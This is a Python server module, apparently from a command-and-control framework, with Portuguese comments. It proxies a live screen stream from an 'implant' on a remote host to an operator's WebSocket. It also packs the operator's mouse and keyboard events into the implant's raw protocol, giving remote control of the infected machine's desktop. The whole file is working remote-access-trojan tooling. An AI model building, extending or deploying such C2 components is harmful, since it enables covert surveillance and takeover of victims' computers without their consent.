"""Proxy VNC: WebSocket do operador ↔ modo STREAM do implant.

O client abre ws://host:8443/api/vnc/{host_id}. O server:
  1. conecta no IMPLANT? Não — o implant só aceita UMA conexão (a sessão
     principal). O VNC é um MODO dentro da sessão: o server manda o quadro
     "STREAM" pela sessão ativa e faz pipe dos frames 'F' (JPEG cru) para
     o WebSocket, e os comandos 'M'/'K' do WS para a sessão.
     Como a sessão é bloqueante (read_frame no loop), o VNC usa um canal
     dedicado: a sessão principal recebe a tarefa especial STREAM e o
     listener troca de modo (sessions em modo stream ficam fora do loop
     de tarefas).
"""

import asyncio
import json

from fastapi import FastAPI, WebSocket, WebSocketDisconnect

from . import db, state
from .crypto import crypt_buf

VNC_MODES: dict[int, asyncio.Queue] = {}   # host_id → fila de frames p/ WS
VNC_INPUT: dict[int, asyncio.Queue] = {}   # host_id → fila de input do WS


def vnc_start(host_id: int) -> bool:
    """Pede para a sessão entrar em modo STREAM."""
    q = state.get_queue(host_id)
    if q.qsize() > 5:
        return False
    q.put_nowait("STREAM")
    VNC_MODES[host_id] = asyncio.Queue()
    VNC_INPUT[host_id] = asyncio.Queue()
    return True


def vnc_stop(host_id: int) -> None:
    VNC_MODES.pop(host_id, None)
    VNC_INPUT.pop(host_id, None)


def vnc_active(host_id: int) -> bool:
    return host_id in VNC_MODES


def vnc_push_frame(host_id: int, frame: bytes) -> None:
    """Listener entrega um quadro 'F' decodificado (w,h,jpeg)."""
    q = VNC_MODES.get(host_id)
    if q:
        if q.qsize() < 30:   # não acumula frames velhos
            q.put_nowait(frame)


def vnc_pop_input(host_id: int) -> bytes | None:
    """Listener consome input do operador ('M'/'K' cru, já montado)."""
    q = VNC_INPUT.get(host_id)
    if q:
        try:
            return q.get_nowait()
        except asyncio.QueueEmpty:
            return None
    return None


def register_vnc_routes(app: FastAPI) -> None:
    @app.websocket("/api/vnc/{host_id}")
    async def vnc_ws(websocket: WebSocket, host_id: int):
        await websocket.accept()
        if not vnc_start(host_id):
            await websocket.send_json({"error": "sessão não disponível"})
            await websocket.close()
            return
        try:
            loop = asyncio.get_event_loop()
            send_task = loop.create_task(_pump_frames(websocket, host_id))
            try:
                while True:
                    # input do operador: {"t":"m","x":..,"y":..,"btn":..,"fl":..}
                    #                 ou {"t":"k","vk":..,"fl":..,"down":..}
                    msg = json.loads(await websocket.receive_text())
                    _queue_input(host_id, msg)
            except WebSocketDisconnect:
                pass
            finally:
                send_task.cancel()
        finally:
            vnc_stop(host_id)

    async def _pump_frames(ws: WebSocket, host_id: int) -> None:
        q = VNC_MODES.get(host_id)
        while q and host_id in VNC_MODES:
            try:
                frame = await asyncio.wait_for(q.get(), timeout=1.0)
            except asyncio.TimeoutError:
                continue
            await ws.send_bytes(frame)


def _queue_input(host_id: int, msg: dict) -> None:
    """Monta o quadro cru do protocolo do implant."""
    import struct
    q = VNC_INPUT.get(host_id)
    if not q:
        return
    t = msg.get("t")
    if t == "m":
        x, y = int(msg.get("x", 0)), int(msg.get("y", 0))
        btn, fl = int(msg.get("btn", 0)), int(msg.get("fl", 0))
        data = b"M" + struct.pack(">iiII", x, y, btn, fl)
    elif t == "k":
        vk, fl = int(msg.get("vk", 0)), int(msg.get("fl", 0))
        down = 1 if msg.get("down") else 0
        data = b"K" + struct.pack(">HHB", vk, fl, down)
    else:
        return
    q.put_nowait(data)
